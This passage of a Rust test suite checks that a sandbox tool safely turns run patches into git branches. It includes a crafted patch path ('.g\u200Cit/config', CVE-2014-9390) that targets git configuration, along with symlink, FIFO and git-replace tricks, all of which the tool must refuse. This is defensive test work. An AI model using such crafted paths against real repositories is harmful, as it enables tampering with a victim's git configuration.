 #!/bin/sh
-echo hi
+echo ho
diff --git a/sub b/sub
deleted file mode 160000
index 1111111..0000000
--- a/sub
+++ /dev/null
@@ -1 +0,0 @@
-Subproject commit {commit}
"
    );
    let outcome = run_in(&dir, &repo, &patch);

    let made = branch(&dir, &repo, &outcome.run_id).unwrap();

    let modes: Vec<_> = git(
        &repo,
        &["diff", "--raw", "--no-renames", "HEAD", &made.commit],
    )
    .lines()
    .map(|l| {
        let (meta, path) = l.split_once('\t').unwrap();
        let fields: Vec<&str> = meta.split(' ').collect();
        format!("{} {} {path}", fields[0], fields[1])
    })
    .collect();
    assert_eq!(
        modes,
        [
            ":100644 100755 README.md",
            ":120000 100644 link",
            ":100755 100755 run.sh",
            ":160000 000000 sub",
        ]
    );
}

#[test]
fn the_patch_limit_of_the_run_counts() {
    let dir = TempDir::new("branch-limit");
    let repo = fixture_repo(&dir);
    std::fs::write(
        repo.join(microbox::PROJECT_POLICY_FILE),
        "[limits]\npatch_bytes = { value = 2097152, reason = \"large fixtures\" }\n",
    )
    .unwrap();
    git(&repo, &["add", microbox::PROJECT_POLICY_FILE]);
    git(&repo, &["commit", "-q", "-m", "project policy"]);
    set_identity(&repo);
    let line = "x".repeat(3 << 19);
    let patch = format!(
        "diff --git a/big b/big\nnew file mode 100644\n--- /dev/null\n+++ b/big\n@@ -0,0 +1 @@\n+{line}\n"
    );
    let runtime = FakeRuntime::new(Script {
        patch: Ok(patch.into_bytes()),
        ..Script::default()
    });
    let mut request = request(&dir, kvm_present(&dir));
    request.policy.base = Some(request.workspace.base.clone());
    let outcome = run(request, &runtime);

    let made = branch(&dir, &repo, &outcome.run_id).unwrap();

    assert_eq!(made.files, ["big"]);
}

#[test]
fn names_that_other_systems_read_as_the_git_directory_do_not_get_on_the_branch() {
    // `.g<U+200C>it`: macOS ignores the character in the middle (CVE-2014-9390).
    let dir = TempDir::new("branch-hfs");
    let patch = "\
diff --git \"a/.g\\342\\200\\214it/config\" \"b/.g\\342\\200\\214it/config\"
new file mode 100644
--- /dev/null
+++ \"b/.g\\342\\200\\214it/config\"
@@ -0,0 +1 @@
+x
";
    let (repo, outcome) = run_with_patch(&dir, patch);

    let error = branch(&dir, &repo, &outcome.run_id).unwrap_err();

    assert!(matches!(error, BranchError::DoesNotApply { .. }), "{error}");
    assert_eq!(microbox_branches(&repo), "");
}

#[test]
fn names_that_differ_only_in_case_or_unicode_form_all_arrive() {
    let dir = TempDir::new("branch-case");
    let new = |name: &str| {
        format!(
            "diff --git a/{name} b/{name}\nnew file mode 100644\n--- /dev/null\n+++ b/{name}\n\
             @@ -0,0 +1 @@\n+{name}\n"
        )
    };
    let names = [
        "SRC/lib.rs",
        "Straße",
        "caf\u{e9}",
        "cafe\u{301}",
        "readme.md",
    ];
    let patch: String = names.iter().map(|n| new(n)).collect();
    let (repo, outcome) = run_with_patch(&dir, &patch);

    let made = branch(&dir, &repo, &outcome.run_id).unwrap();

    for name in names {
        let spec = format!("{}:{name}", made.commit);
        assert_eq!(git(&repo, &["show", &spec]), format!("{name}\n"));
    }
    assert_eq!(
        git(&repo, &["show", &format!("{}:README.md", made.commit)]),
        "base readme\n"
    );
}

#[test]
fn a_patch_that_does_not_apply_leaves_no_branch() {
    let dir = TempDir::new("branch-stale");
    let (repo, outcome) = run_with_patch(&dir, &MODIFY_LIB.replace("-b\n", "-not-there\n"));
    let before = snapshot(&repo);

    let error = branch(&dir, &repo, &outcome.run_id).unwrap_err();

    assert!(matches!(error, BranchError::DoesNotApply { .. }), "{error}");
    assert_eq!(error.exit_code(), ExitCode::BranchRefused);
    assert!(error.to_string().contains("src/lib.rs"), "{error}");
    assert_eq!(before, snapshot(&repo));
}

#[test]
fn results_that_are_links_or_pipes_are_not_read() {
    let dir = TempDir::new("branch-links");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    for file in [&outcome.patch_file, &outcome.events_file] {
        let file = file.as_ref().unwrap();
        let elsewhere = dir.path().join("elsewhere");
        std::fs::rename(file, &elsewhere).unwrap();

        std::os::unix::fs::symlink(&elsewhere, file).unwrap();
        let linked = branch(&dir, &repo, &outcome.run_id).unwrap_err();
        std::fs::remove_file(file).unwrap();
        let made = std::process::Command::new("mkfifo").arg(file).status();
        assert!(made.unwrap().success());
        let pipe = branch(&dir, &repo, &outcome.run_id).unwrap_err();

        assert!(matches!(linked, BranchError::Unreadable { .. }), "{linked}");
        assert!(matches!(pipe, BranchError::Unreadable { .. }), "{pipe}");
        std::fs::rename(&elsewhere, file).unwrap();
    }
}

#[test]
fn a_replacement_of_the_base_commit_does_not_count() {
    let dir = TempDir::new("branch-replace");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    let base = git(&repo, &["rev-parse", "HEAD"]);
    let empty_tree = git(&repo, &["mktree", "--missing"]);
    let other = git(&repo, &["commit-tree", empty_tree.trim(), "-m", "other"]);
    git(&repo, &["replace", base.trim(), other.trim()]);

    let made = branch(&dir, &repo, &outcome.run_id).unwrap();

    git(&repo, &["replace", "-d", base.trim()]);
    assert_lib_modified(&repo, &outcome, &made);
}

#[test]
fn what_a_killed_branch_command_leaves_is_removed_by_the_next_run_and_nothing_behind_its_links() {
    let dir = TempDir::new("branch-killed");
    let (repo, first) = run_with_patch(&dir, MODIFY_LIB);
    let left = dir
        .path()
        .join("worktrees")
        .join(RunId::generate().as_str());
    std::fs::create_dir(&left).unwrap();
    for name in ["objects", "refs"] {
        std::os::unix::fs::symlink(repo.join(".git").join(name), left.join(name)).unwrap();
    }

    let second = run_in(&dir, &repo, MODIFY_LIB);

    assert!(!left.exists());
    for outcome in [first, second] {
        branch(&dir, &repo, &outcome.run_id).unwrap();
    }
}

/// A link where the worktrees directory belongs could be anybody's, in a temporary directory
/// that all users share (#157).
#[test]
fn a_worktrees_directory_that_is_a_link_is_not_used() {
    let dir = TempDir::new("branch-linked-worktrees");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    let worktrees = dir.path().join("worktrees");
    let elsewhere = dir.path().join("elsewhere");
    std::fs::remove_dir_all(&worktrees).unwrap();
    std::fs::create_dir(&elsewhere).unwrap();
    std::os::unix::fs::symlink(&elsewhere, &worktrees).unwrap();

    let refused = branch(&dir, &repo, &outcome.run_id);

    let error = refused.unwrap_err().to_string();
    assert!(error.contains("worktrees"), "{error}");
    assert_eq!(microbox_branches(&repo), "");
}

#[test]
fn the_worktrees_directory_is_closed_to_other_users() {
    use std::os::unix::fs::{MetadataExt, PermissionsExt};
    let dir = TempDir::new("branch-closed-worktrees");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    let worktrees = dir.path().join("worktrees");
    std::fs::set_permissions(&worktrees, std::fs::Permissions::from_mode(0o775)).unwrap();

    branch(&dir, &repo, &outcome.run_id).unwrap();

    let mode = worktrees.metadata().unwrap().mode();
    assert_eq!(format!("{:o}", mode & 0o7777), "700");
}
